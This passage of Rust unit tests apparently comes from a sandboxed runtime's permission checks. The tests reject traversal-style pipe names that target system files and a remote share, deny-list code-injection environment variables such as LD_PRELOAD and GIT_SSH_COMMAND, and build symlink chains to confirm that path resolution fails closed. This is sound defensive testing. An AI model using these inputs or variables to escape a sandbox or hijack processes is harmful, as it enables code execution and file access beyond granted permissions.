        assert!(perms.check_net("ff02::2").is_err());
    }

    #[test]
    fn test_windows_pipe_normalization_and_scope() {
        assert_eq!(
            normalize_windows_pipe_name("my-pipe").unwrap(),
            r"\\.\pipe\my-pipe"
        );
        assert_eq!(
            normalize_windows_pipe_name(r"\\.\pipe\my-pipe").unwrap(),
            r"\\.\pipe\my-pipe"
        );
        assert_eq!(
            normalize_windows_pipe_name(r"\\.\PIPE\app\sub").unwrap(),
            r"\\.\pipe\app\sub"
        );

        for bad in [
            "",
            r"\\?\C:\Windows\win.ini",
            r"\\.\C:\secret.txt",
            r"\\evil-server\share\file",
            r"//?/C:/Windows/win.ini",
            r"..\secret",
            r"\\.\pipe\foo\..\bar",
            r"\\.\pipe\.",
            "foo/bar",
            "foo:bar",
            "bad\0name",
        ] {
            assert!(
                normalize_windows_pipe_name(bad).is_err(),
                "expected rejection for {bad:?}"
            );
            assert!(
                !check_pipe_scope(&PermissionScope::AllowAll, bad),
                "AllowAll pipe check must still reject {bad:?}"
            );
        }

        let scope = PermissionScope::AllowList(vec!["pipe:my-pipe".into()]);
        assert!(check_pipe_scope(&scope, "my-pipe"));
        assert!(check_pipe_scope(&scope, r"\\.\pipe\MY-PIPE"));
        assert!(!check_pipe_scope(&scope, "other-pipe"));
        assert!(!check_pipe_scope(&scope, r"\\?\C:\Windows\win.ini"));
    }

    #[test]
    fn test_sandbox_gates_secret_store_and_dangerous_run_env() {
        let unrestricted = Permissions::allow_all();
        assert!(!unrestricted.is_sandboxed());
        assert!(unrestricted.check_secret_store("os.protect").is_ok());
        assert!(unrestricted.check_run_env("LD_PRELOAD").is_ok());

        let denied = Permissions::deny_all();
        assert!(denied.is_sandboxed());
        let protect_err = denied.check_secret_store("os.protect").unwrap_err();
        assert!(protect_err.contains("requires unrestricted permissions"));
        assert!(!protect_err.contains("under --sandbox"));
        assert!(denied.check_secret_store("os.unprotect").is_err());
        assert!(denied.check_run_env("SAFE_VAR").is_err());

        let restricted_run =
            Permissions::deny_all().with_run(PermissionScope::AllowList(vec!["echo".into()]));
        assert!(restricted_run.is_sandboxed());
        assert!(restricted_run.check_secret_store("os.protect").is_err());
        for allowed in [
            "SAFE_VAR",
            "EDITOR",
            "VISUAL",
            "PAGER",
            "NO_PROXY",
            "GIT_AUTHOR_NAME",
            "GIT_COMMITTER_EMAIL",
        ] {
            assert!(
                restricted_run.check_run_env(allowed).is_ok(),
                "expected {allowed} to be allowed"
            );
        }
        for dangerous in [
            "LD_PRELOAD",
            "ld_library_path",
            "DYLD_INSERT_LIBRARIES",
            "DYLD_LIBRARY_PATH",
            "PATH",
            "IFS",
            "BASH_ENV",
            "ENV",
            "PYTHONSTARTUP",
            "NODE_OPTIONS",
            "RUSTC_WRAPPER",
            "PERL5OPT",
            "RUBYOPT",
            "BASH_FUNC_foo%%",
            "GIT_SSH_COMMAND",
            "GIT_CONFIG_GLOBAL",
            "GIT_CONFIG_KEY_0",
            "GIT_CONFIG_VALUE_0",
            "GIT_EXEC_PATH",
        ] {
            assert!(
                restricted_run.check_run_env(dangerous).is_err(),
                "expected {dangerous} to be blocked"
            );
        }
    }

    #[cfg(unix)]
    #[test]
    fn test_resolve_path_depth_fails_closed_past_limit() {
        let base = std::env::temp_dir().join(format!("neyuki_sym_depth_{}", std::process::id()));
        let safe_dir = base.join("safe");
        let outside = base.join("outside");
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&safe_dir).unwrap();
        std::fs::create_dir_all(&outside).unwrap();

        // Build an 18-hop dangling symlink chain inside `safe` pointing outside.
        let mut prev = outside.join("nonexistent_secret.txt");
        for idx in (0..18).rev() {
            let link = safe_dir.join(format!("hop_{idx}"));
            std::os::unix::fs::symlink(&prev, &link).unwrap();
            prev = link;
        }

        // Also build a direct 2-node symlink loop inside `safe`.
        let loop_a = safe_dir.join("loop_a");
        let loop_b = safe_dir.join("loop_b");
        std::os::unix::fs::symlink(&loop_b, &loop_a).unwrap();
        std::os::unix::fs::symlink(&loop_a, &loop_b).unwrap();

        let safe_str = safe_dir.to_string_lossy().into_owned();
        let perms = Permissions::deny_all()
            .with_read(PermissionScope::AllowList(vec![safe_str.clone()]))
            .with_write(PermissionScope::AllowList(vec![safe_str]));

        let entry = safe_dir.join("hop_0");
        assert!(resolve_path(&entry.to_string_lossy()).is_err());
        assert!(perms.check_read(&entry.to_string_lossy()).is_err());
        assert!(perms.check_write(&entry.to_string_lossy()).is_err());
        assert!(perms.check_read(&loop_a.to_string_lossy()).is_err());

        let _ = std::fs::remove_dir_all(&base);
    }
}
